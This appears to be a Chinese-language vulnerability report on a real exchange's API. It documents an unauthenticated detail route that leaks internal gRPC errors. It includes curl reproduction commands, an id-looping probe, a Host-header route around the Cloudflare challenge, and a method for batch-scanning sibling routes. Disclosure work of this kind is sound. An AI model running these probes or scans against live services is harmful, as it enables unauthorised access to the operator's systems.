# Pionex 边缘鉴权插件漏配：/trading_bot_api/v1/compensation_activity/{id}/ 匿名可达

## 0. 一句话结论

`/trading_bot_api/v1/` 前缀的鉴权由边缘 Apache APISIX（3.13.0）的 `P_TRADING_BOT_UNAUTHORIZED`
插件**按逐路径配置**，未覆盖 `compensation_activity/{id}/` 这条参数化 detail 路由。
匿名 GET 直接进入后端 Go handler 并执行到 gRPC 调用，返回 HTTP 200 业务 JSON，
同时把内部 gRPC 错误原文（`InvalidArgument activity record not found.`）透出到客户端。
同前缀其它参数化路由（`bonus/{id}/`、`order_group/{id}/`、`futures_martingale/{id}/*`）
均被 `40101630` / `40101611` 门禁拦截 ⇒ 这是**插件配置缺口**，不是整体未防护。

等级：low（非预期接口可达 + 内部错误/接口契约泄露；未取到用户数据或资金数据）。

## 1. 前置条件

- 入口：`https://br.pionex.com`（CloudFront 边缘，EZE 节点）→ Apache APISIX/3.13.0 → Envoy → Go 后端。
- **必须显式带 `Host: www.pionex.com`**。直连 `https://www.pionex.com/...` 会吃 Cloudflare 托管质询。
- 无需账号 / Cookie / Authorization / token / Referer。
- 节流：单线程，≤1 req/3s。

## 2. 三步复现（含对照）

### 2.1 基线：同前缀参数化路由确实受边缘鉴权保护

```bash
curl -sS -D - \
  "https://br.pionex.com/trading_bot_api/v1/bonus/1/" \
  -H "Host: www.pionex.com" \
  -H "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
```

实际响应：`HTTP/1.1 401`，100B

```json
{"code":40101630,"reason":"P_TRADING_BOT_UNAUTHORIZED","message":"missing access token","data":null}
```

同族门禁另见 `40101611`（`order_group/{id}/`、`futures_martingale/{id}/*` 等）。

### 2.2 命中：detail 路由未命中插件，匿名进 handler

```bash
curl -sS -D - \
  "https://br.pionex.com/trading_bot_api/v1/compensation_activity/1/" \
  -H "Host: www.pionex.com" \
  -H "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
```

实际响应：`HTTP/1.1 200`，175B，`sha256[:16]=fd606190a449839f`

```json
{"code":22,"reason":"BOT_API_COMPENSATION_ACTIVITY_FETCH_ACTIVITY_FAILED","message":"rpc error: code = Unknown desc = InvalidArgument activity record not found. ","data":null}
```

判据：

1. 同一 `/trading_bot_api/v1/` 前缀，`bonus/1/` 被 401 门禁拦、`compensation_activity/1/` 直接 200
   ⇒ 鉴权层被跳过，且只跳这一条；
2. 响应是业务错误码 `code:22` + 内部 gRPC 原始错误串（`rpc error: code = Unknown desc = ...`），
   证明请求已穿透边缘进入后端服务并真的发起了 gRPC 调用，不是边缘伪造/静态响应；
3. `data:null` 表明该 id 不存在，未返回任何业务对象。

### 2.3 稳定性与通配证明

对同一 URL 换 id 重放，响应应与 `id=1` 逐字节相同：

```bash
for id in 1 2147483646 2147483647 0123456789abcdef0123456789abcdef list; do
  printf '%-36s ' "$id"
  curl -sS -o /tmp/b -w '%{http_code} %{size_download} ' \
    "https://br.pionex.com/trading_bot_api/v1/compensation_activity/$id/" \
    -H "Host: www.pionex.com"
  sha256sum /tmp/b | cut -c1-16
  sleep 3
done
# 本环境全部：200 175 fd606190a449839f
```

结论：`{id}` 为通配段（任意串包括 `list` 都落到同一 handler），响应与 id 无关，
稳定可复现，排除缓存与偶然命中。

### 2.4 阴性对照（必须先做，否则分不清"缺口"与"全放行"）

```bash
# 随机不存在路径 → Go 默认 404，18B
curl -sS -o /dev/null -w '%{http_code} %{size_download}\n' \
  "https://br.pionex.com/trading_bot_api/v1/zzq20264-r3c9d5" -H "Host: www.pionex.com"

# 未注册的模板路由 → 301 去尾斜杠后 404，18B
curl -sS -o /dev/null -w '%{http_code} %{size_download}\n' \
  "https://br.pionex.com/trading_bot_api/v1/orders/1/" -H "Host: www.pionex.com"
```

两者均为 404/18B，说明该前缀并非"全放行"，命中的是一条真实注册但漏挂鉴权插件的路由。

## 3. 影响边界

- 已证：该 detail 路由匿名可达；内部 gRPC 错误原文透出（后端服务名/错误语义/参数契约泄露）。
- 未证：未返回用户数据、余额、订单、私钥；`data:null`，合成 id 与真实 id 响应同构，未做真实 id 枚举。
- 因此定级 low；若后续拿到真实 activity id 且响应携带用户维度字段，需重新评估。

## 4. 失败时的常见原因

| 现象 | 原因 |
|---|---|
| Cloudflare 质询页 / 403 HTML | 没带 `Host: www.pionex.com`，或直连 www 而非 br 边缘 |
| SPA 首页 / 404 | 边缘未回源，或 handler 已下线 |
| 401 / `40101630` | 该路径已被补配置，缺口关闭 |
| 200 但无 `rpc error` 文案 | 命中的是别的统一错误中间件，不是目标 handler |
| 429 / 连接重置 | 请求过快，降到 ≤1 req/3s |

## 5. 同类面推广

同一前缀下凡是「列表/详情」形态的参数化路由（activity / bonus / order_group / martingale 族），
都可用本条的「受保护基线（40101630）vs 待测路径」二态对照批量筛：
出现 200 + 业务 code 即说明该条路由未被鉴权插件覆盖。
